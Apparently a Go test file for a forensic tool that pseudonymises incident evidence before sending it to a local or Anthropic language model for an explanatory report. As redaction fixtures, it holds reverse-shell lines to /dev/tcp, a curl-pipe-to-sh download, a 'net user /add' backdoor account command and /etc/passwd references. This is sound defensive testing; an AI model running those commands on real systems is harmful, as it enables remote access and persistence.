package parecer

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

func TestTrocar(t *testing.T) {
	a := NovosApelidos()
	a.AdicionarMaquina("srv-web01.empresaalfa.com.br")
	a.AdicionarOculto("Empresa Alfa")
	casos := []struct{ entrada, saida string }{
		{"logon de joao.silva em SRV-WEB01", ""},
		{"/home/joao.silva/.ssh/authorized_keys alterado", "/home/USUARIO_1/.ssh/authorized_keys alterado"},
		{"conta joao.silva criada", "conta USUARIO_1 criada"},
		{"/usr/bin/curl http://198.51.100.7:8080/a/b.sh | sh", "/usr/bin/curl http://IP_EXTERNO_1:8080/… | sh"},
		{"bash -i >& /dev/tcp/198.51.100.7/4444 0>&1", "bash -i >& /dev/tcp/IP_EXTERNO_1/4444 0>&1"},
		{"/usr/local/bin/atualiza-alfa.sh: suspeito", "/usr/local/bin/ARQ_1.sh: suspeito"},
		{"de novo /usr/local/bin/atualiza-alfa.sh", "de novo /usr/local/bin/ARQ_1.sh"},
		{"/etc/cron.d/backup-alfa e /etc/passwd", "/etc/cron.d/ARQ_2 e /etc/passwd"},
		{"origem 10.1.2.3 e 127.0.0.1 e 0.0.0.0", "origem IP_INTERNO_1 e 127.0.0.1 e 0.0.0.0"},
		{`C:\Users\maria\AppData\Local\Temp\nota fiscal.exe rodou`, `C:\Users\USUARIO_2\AppData\Local\Temp\ARQ_3.exe rodou`},
		{`"C:\\Windows\\System32\\cmd.exe" /c whoami`, `"C:\Windows\System32\cmd.exe" /c whoami`},
		{`C:\Dados\Folha\salarios.xlsx`, `C:\ARQ_4.xlsx`},
		{`cópia para \\fs01\rh$\folha.zip`, `cópia para \\MAQUINA_3\ARQ_5.zip`},
		{`net user tecnico Senha@2027 /add`, `net user USUARIO_3 [segredo omitido] /add`},
		{"mysql -u app --password=Tr0ub4dor token: abc123 e senha errada", "mysql -u app --password=[segredo omitido] token: [segredo omitido] e senha errada"},
		{"12 falhas de logon para paula.souza", "12 falhas de logon para USUARIO_4"},
		{"Programa em pasta temporária ou de usuário: ATUALIZA.EXE, por Administrators", "Programa em pasta temporária ou de usuário: ATUALIZA.EXE, por Administrators"},
		{`Prefetch: \VOLUME{01dd8c56f7b06f5d-60f7ca9e}\USERS\PUBLIC\FERRAMENTAS-ALFA\X.EXE`, `Prefetch: \VOLUME{01dd8c56f7b06f5d-60f7ca9e}\USERS\PUBLIC\ARQ_6.EXE`},
		{"contato ana@empresaalfa.com.br", "contato EMAIL_1"},
		{"consulta a cdn.malicioso.xyz e a intranet.empresaalfa.com.br", "consulta a DOMINIO_1 e a DOMINIO_2"},
		{"sha256 aeaebd9f3456cf6edc4df4d78732022e610912ae067f66c34732231922f517cd", "sha256 HASH_1"},
		{"SID S-1-5-21-1111111111-2222222222-3333333333-1001 e S-1-5-18", "SID SID_1 e S-1-5-18"},
		{"mac b6:32:88:e9:b5:76 às 01:53:42", "mac MAC_1 às 01:53:42"},
		{"vizinho fe80::1ff:fe23:4567:890a e ::1", "vizinho IP_INTERNO_2 e ::1"},
		{"relatório da Empresa Alfa, regra lnx.persistencia.cron_script", "relatório da TERMO_1, regra lnx.persistencia.cron_script"},
		{"usuário root e SYSTEM seguem", "usuário root e SYSTEM seguem"},
		{`TargetUserName="carlos" LogonType=10`, `TargetUserName="USUARIO_5" LogonType=10`},
	}
	for _, c := range casos {
		a.Aprender(c.entrada)
	}
	var tudo strings.Builder
	for _, c := range casos {
		s := a.Trocar(c.entrada)
		tudo.WriteString(s + "\n")
		if c.saida != "" && s != c.saida {
			t.Errorf("Trocar(%q)\n   deu %q\n queria %q", c.entrada, s, c.saida)
		}
	}
	for _, real := range []string{"joao", "maria", "carlos", "tecnico", "paula", "Senha@2027", "Tr0ub4dor", "abc123", "srv-web01", "empresaalfa", "Empresa Alfa", "198.51.100.7", "10.1.2.3", "atualiza-alfa", "ferramentas-alfa", "nota fiscal", "salarios", "fs01", "folha", "malicioso", "aeaebd9f", "b6:32", "fe80"} {
		if strings.Contains(strings.ToLower(tudo.String()), strings.ToLower(real)) {
			t.Errorf("%q passou pela troca:\n%s", real, tudo.String())
		}
	}
	if v := a.Conferir(tudo.String()); len(v) != 0 {
		t.Errorf("Conferir acusou %v no texto trocado", v)
	}
	if v := a.Conferir("o servidor srv-web01 respondeu a 198.51.100.7"); len(v) != 2 {
		t.Errorf("Conferir deveria acusar a máquina e o endereço, acusou %v", v)
	}
	// A volta devolve os nomes, inclusive o fim do caminho com a extensão.
	volta := a.Voltar("USUARIO_1 gravou /usr/local/bin/ARQ_1.sh e falou com IP_EXTERNO_1; ARQ_99 não existe")
	if volta != "joao.silva gravou /usr/local/bin/atualiza-alfa.sh e falou com 198.51.100.7; ARQ_99 não existe" {
		t.Errorf("Voltar deu %q", volta)
	}
	// Texto que já traz os caracteres internos das fichas não quebra nem vaza.
	if s := a.Trocar("x \uE0000\uE001 /home/joao.silva/a"); strings.Contains(s, "joao") || strings.ContainsRune(s, fichaIni) {
		t.Errorf("ficha forjada: %q", s)
	}
}

func FuzzTrocar(f *testing.F) {
	f.Add("logon de joao em /home/joao/x às 10.0.0.1 http://a.com/b C:\\Users\\joao\\a.exe")
	f.Add("\uE0001\uE001 \\\\srv\\c$ ::ffff:1.2.3.4 a@b.co")
	f.Fuzz(func(t *testing.T, s string) {
		a := NovosApelidos()
		a.AdicionarMaquina("srv-web01")
		a.AdicionarTermo(clUsuario, "joao")
		a.Aprender(s)
		r := a.Trocar(s)
		if strings.ContainsRune(r, fichaIni) || strings.ContainsRune(r, fichaFim) {
			t.Fatalf("ficha sobrou em %q", r)
		}
		if v := a.Conferir(r); len(v) != 0 {
			t.Fatalf("Trocar(%q) = %q deixou passar %v", s, r, v)
		}
		a.Voltar(r)
	})
}

// analiseDeTeste grava uma pasta de análise mínima, com nomes "reais".
func analiseDeTeste(t *testing.T) string {
	t.Helper()
	dir := t.TempDir()
	js := `{"ferramenta":"pentefino-forense teste","coleta":"srv-web01_INC-2027-001_20270112T090000Z.zip","integridade_ok":true,
"veredito":"Comprometimento provável.","nivel":"crítica","contagem_por_severidade":{"crítica":1,"alta":1,"info":3},
"host":{"hostname":"srv-web01","so":"linux"},"risco":{"pontuacao":88,"faixa":"crítico"},"avisos":["auditd ausente em /var/log/audit"],
"achados":[
 {"regra":"lnx.persistencia.cron_script","severidade":"crítica","titulo":"Script chamado pelo cron contém comando suspeito: /usr/local/bin/atualiza-alfa.sh","explicacao":"Um script agendado abre conexão para fora."},
 {"regra":"lnx.contas.nova","severidade":"alta","titulo":"Conta criada: suporte.alfa","explicacao":"Conta nova desde a linha de base."}],
"historia":{"fases":["Permanência na máquina"],"inicio_utc":"2027-01-12T08:10:00Z","fim_utc":"2027-01-12T08:40:00Z",
 "lacunas":["Não há indício de como o acesso começou."],
 "passos":[
  {"horario_utc":"2027-01-12T08:10:00Z","fase":"Permanência na máquina","texto":"Conta criada: suporte.alfa","detalhe":"useradd suporte.alfa por carla de 10.20.30.40 senha=Segredo!123","severidade":"alta","regra":"lnx.contas.nova","tecnica":"T1136.001"},
  {"horario_utc":"2027-01-12T08:40:00Z","fase":"Permanência na máquina","texto":"Script chamado pelo cron contém comando suspeito: /usr/local/bin/atualiza-alfa.sh","detalhe":"/usr/local/bin/atualiza-alfa.sh: bash -i >& /dev/tcp/203.0.113.9/4444 0>&1","severidade":"crítica","regra":"lnx.persistencia.cron_script","tecnica":"T1053.003"}],
 "sem_data":[{"fase":"Outros indícios","texto":"Chave SSH nova em /home/carla/.ssh/authorized_keys","severidade":"média","regra":"lnx.ssh.chave"}]}}`
	if err := os.WriteFile(filepath.Join(dir, "achados.json"), []byte(js), 0o644); err != nil {
		t.Fatal(err)
	}
	return dir
}

var reaisDoTeste = []string{"Segredo!123", "srv-web01", "atualiza-alfa", "suporte.alfa", "carla", "10.20.30.40", "203.0.113.9", "INC-2027-001"}

func semReais(t *testing.T, onde, corpo string) {
	t.Helper()
	for _, r := range reaisDoTeste {
		if strings.Contains(strings.ToLower(corpo), strings.ToLower(r)) {
			t.Errorf("%s: o valor real %q foi enviado:\n%s", onde, r, corpo)
		}
	}
}

func TestExplicarComOllama(t *testing.T) {
	dir := analiseDeTeste(t)
	var corpo string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/tags":
			io.WriteString(w, `{"models":[{"name":"modelo-local:8b"}]}`)
		case "/api/chat":
			b, _ := io.ReadAll(r.Body)
			corpo = string(b)
			json.NewEncoder(w).Encode(map[string]any{"message": map[string]string{"role": "assistant", "content": "## O que parece ter acontecido\nA conta USUARIO_1 foi criada em MAQUINA_1 e /usr/local/bin/ARQ_1.sh fala com IP_EXTERNO_1."}})
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	if !NaPropriaMaquina(srv.URL) || NaPropriaMaquina("http://10.0.0.5:11434") || NaPropriaMaquina("https://api.anthropic.com") {
		t.Fatal("NaPropriaMaquina errou")
	}
	p, err := Preparar(Opcoes{Pasta: dir, Agora: time.Date(2027, 1, 12, 9, 30, 0, 0, time.UTC)})
	if err != nil {
		t.Fatal(err)
	}
	if p.Resumo.Passos != 3 || !strings.Contains(p.Enviado, "trecho da evidência") {
		t.Fatalf("resumo inesperado (%d passos):\n%s", p.Resumo.Passos, p.Enviado)
	}
	semReais(t, "arquivo do enviado", p.Enviado)
	arq, err := p.Explicar(context.Background(), &Ollama{Endereco: srv.URL})
	if err != nil {
		t.Fatal(err)
	}
	semReais(t, "corpo do pedido", corpo)
	var pedido struct {
		Model    string
		Stream   bool
		Messages []struct{ Role, Content string }
	}
	if err := json.Unmarshal([]byte(corpo), &pedido); err != nil || pedido.Model != "modelo-local:8b" || pedido.Stream || len(pedido.Messages) != 2 {
		t.Fatalf("pedido ao Ollama: %v %+v", err, pedido)
	}
	if gravado, _ := os.ReadFile(filepath.Join(dir, ArquivoEnviado)); !strings.Contains(string(gravado), pedido.Messages[1].Content) || !strings.Contains(string(gravado), pedido.Messages[0].Content) {
		t.Error("o arquivo do enviado não traz exatamente o que foi enviado")
	}
	md, _ := os.ReadFile(arq)
	for _, quer := range []string{"Texto gerado automaticamente", "modelo-local:8b", "suporte.alfa foi criada em srv-web01", "/usr/local/bin/atualiza-alfa.sh fala com 203.0.113.9", "12/01/2027 09:30 UTC"} {
		if !strings.Contains(string(md), quer) {
			t.Errorf("parecer sem %q:\n%s", quer, md)
		}
	}
	info, _ := os.Stat(filepath.Join(dir, ArquivoApelidos))
	var tabela map[string]string
	dados, _ := os.ReadFile(filepath.Join(dir, ArquivoApelidos))
	if json.Unmarshal(dados, &tabela) != nil || tabela["MAQUINA_1"] != "srv-web01" {
		t.Errorf("tabela de volta: %s", dados)
	}
	if info.Mode().Perm()&0o077 != 0 && os.PathSeparator == '/' {
		t.Errorf("tabela de volta legível por outros: %v", info.Mode())
	}
}

func TestExplicarComAnthropic(t *testing.T) {
	dir := analiseDeTeste(t)
	var pedidos atomic.Int32
	var corpo string
	var cab http.Header
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		n := pedidos.Add(1)
		b, _ := io.ReadAll(r.Body)
		corpo, cab = string(b), r.Header.Clone()
		switch {
		case r.URL.Path != "/v1/messages" || r.Method != http.MethodPost:
			http.NotFound(w, r)
		case n == 1: // conta sem o recurso de reserva
			w.WriteHeader(400)
			io.WriteString(w, `{"type":"error","error":{"type":"invalid_request_error","message":"Unexpected value(s) `+"`server-side-fallback-2026-07-01`"+` for the `+"`anthropic-beta`"+` header."}}`)
		case n == 2: // sobrecarga: tenta de novo
			w.WriteHeader(529)
			io.WriteString(w, `{"type":"error","error":{"type":"overloaded_error","message":"Overloaded"}}`)
		default:
			io.WriteString(w, `{"id":"msg_1","type":"message","model":"claude-opus-5-5","stop_reason":"end_turn","content":[{"type":"thinking","thinking":""},{"type":"text","text":"## O que parece ter acontecido\nIndício de permanência em MAQUINA_1."}]}`)
		}
	}))
	defer srv.Close()
	// Para fora da máquina, o padrão do comando é não mandar trechos.
	p, err := Preparar(Opcoes{Pasta: dir, SemTrechos: true, Ocultar: []string{"Alfa"}})
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(p.Enviado, "trecho da evidência") || strings.Contains(p.Enviado, "Segredo") {
		t.Fatalf("trecho enviado mesmo com SemTrechos:\n%s", p.Enviado)
	}
	c := &Anthropic{Endereco: srv.URL, Chave: "chave-de-teste", Espera: time.Millisecond}
	arq, err := p.Explicar(context.Background(), c)
	if err != nil {
		t.Fatal(err)
	}
	if pedidos.Load() != 3 {
		t.Errorf("esperava 3 pedidos (sem reserva, sobrecarga, sucesso), foram %d", pedidos.Load())
	}
	semReais(t, "corpo do pedido", corpo)
	var pedido map[string]any
	if err := json.Unmarshal([]byte(corpo), &pedido); err != nil {
		t.Fatal(err)
	}
	if pedido["model"] != ModeloAnthropic || pedido["system"] != Instrucoes || pedido["fallbacks"] != nil || pedido["temperature"] != nil {
		t.Errorf("pedido inesperado: %v", pedido)
	}
	if cab.Get("x-api-key") != "chave-de-teste" || cab.Get("anthropic-version") != versaoAnthropic || cab.Get("anthropic-beta") != "" {
		t.Errorf("cabeçalhos: %v", cab)
	}
	md, _ := os.ReadFile(arq)
	if !strings.Contains(string(md), "permanência em srv-web01") || !strings.Contains(string(md), "sem trechos de evidência") || strings.Contains(string(md), "chave-de-teste") {
		t.Errorf("parecer:\n%s", md)
	}
}

func TestErrosDoModelo(t *testing.T) {
	resposta := func(status int, corpo string) *Anthropic {
		srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			w.WriteHeader(status)
			io.WriteString(w, corpo)
		}))
		t.Cleanup(srv.Close)
		return &Anthropic{Endereco: srv.URL, Chave: "k", Espera: time.Millisecond}
	}
	casos := []struct {
		nome   string
		c      *Anthropic
		contem string
	}{
		{"recusa", resposta(200, `{"stop_reason":"refusal","stop_details":{"type":"refusal","category":"cyber"},"content":[]}`), "recusou o pedido (categoria cyber)"},
		{"chave", resposta(401, `{"type":"error","error":{"type":"authentication_error","message":"invalid x-api-key"}}`), "ANTHROPIC_API_KEY"},
		{"modelo", resposta(404, `{"type":"error","error":{"type":"not_found_error","message":"model: x"}}`), "não conhece o modelo"},
		{"limite", resposta(429, `{"type":"error","error":{"type":"rate_limit_error","message":"x"}}`), "429"},
		{"fora", resposta(503, `não é json`), "fora ou sobrecarregada"},
		{"vazio", resposta(200, `{"stop_reason":"end_turn","content":[]}`), "sem texto"},
		{"sem chave", &Anthropic{Endereco: "http://127.0.0.1:1"}, "ANTHROPIC_API_KEY"},
	}
	for _, c := range casos {
		_, _, err := c.c.Gerar(context.Background(), "i", "p")
		if err == nil || !strings.Contains(err.Error(), c.contem) {
			t.Errorf("%s: erro %v, queria conter %q", c.nome, err, c.contem)
		}
	}
	if _, _, err := (&Ollama{Endereco: "http://127.0.0.1:1"}).Gerar(context.Background(), "i", "p"); err == nil || !strings.Contains(err.Error(), "não consegui falar com o Ollama") {
		t.Errorf("Ollama fora do ar: %v", err)
	}
	// Análise sem incidente e pasta errada.
	dir := t.TempDir()
	if _, err := Preparar(Opcoes{Pasta: dir}); err == nil {
		t.Error("pasta sem achados.json deveria falhar")
	}
	os.WriteFile(filepath.Join(dir, "achados.json"), []byte(`{"nivel":"info","achados":[]}`), 0o644)
	if _, err := Preparar(Opcoes{Pasta: dir}); err != ErroNadaAExplicar {
		t.Errorf("sem história: %v", err)
	}
}

// As análises reais do repositório e do laboratório passam pela troca sem
// deixar o nome da máquina nem endereço no texto a enviar.
func TestAnaliseDaDemonstracao(t *testing.T) {
	pastas := []string{"../../docs/exemplos/demonstracao/saida/analise"}
	if extra := os.Getenv("PENTEFINO_ANALISES"); extra != "" {
		pastas = append(pastas, strings.Split(extra, ":")...)
	}
	for _, origem := range pastas {
		dados, err := os.ReadFile(filepath.Join(origem, "achados.json"))
		if err != nil {
			t.Fatal(err)
		}
		dir := t.TempDir()
		os.WriteFile(filepath.Join(dir, "achados.json"), dados, 0o644)
		p, err := Preparar(Opcoes{Pasta: dir})
		if err == ErroNadaAExplicar { // máquina limpa
			t.Logf("%s: nada a explicar", origem)
			continue
		}
		if err != nil {
			t.Fatalf("%s: %v", origem, err)
		}
		var a analise
		json.Unmarshal(dados, &a)
		host, _ := a.Host["hostname"].(string)
		corpo := strings.ToLower(p.Resumo.Texto)
		if host == "" || strings.Contains(corpo, strings.ToLower(host)) {
			t.Errorf("%s: máquina %q no texto enviado", origem, host)
		}
		if reIPv4.MatchString(strings.NewReplacer("127.0.0.1", "", "0.0.0.0", "").Replace(p.Resumo.Texto)) || reHash.MatchString(p.Resumo.Texto) || strings.Contains(corpo, "/home/lab") {
			t.Errorf("%s: endereço, hash ou pasta pessoal no texto enviado", origem)
		}
		if saida := os.Getenv("PENTEFINO_PARECER_MOSTRAR"); saida != "" {
			os.WriteFile(filepath.Join(saida, strings.ReplaceAll(strings.Trim(origem, "./"), "/", "_")+".txt"), []byte(p.Enviado), 0o644)
		}
		t.Logf("%s: %d indícios, %d apelidos, %d caracteres", origem, p.Resumo.Passos, p.Resumo.Apelidos.Total(), len(p.Enviado))
	}
}
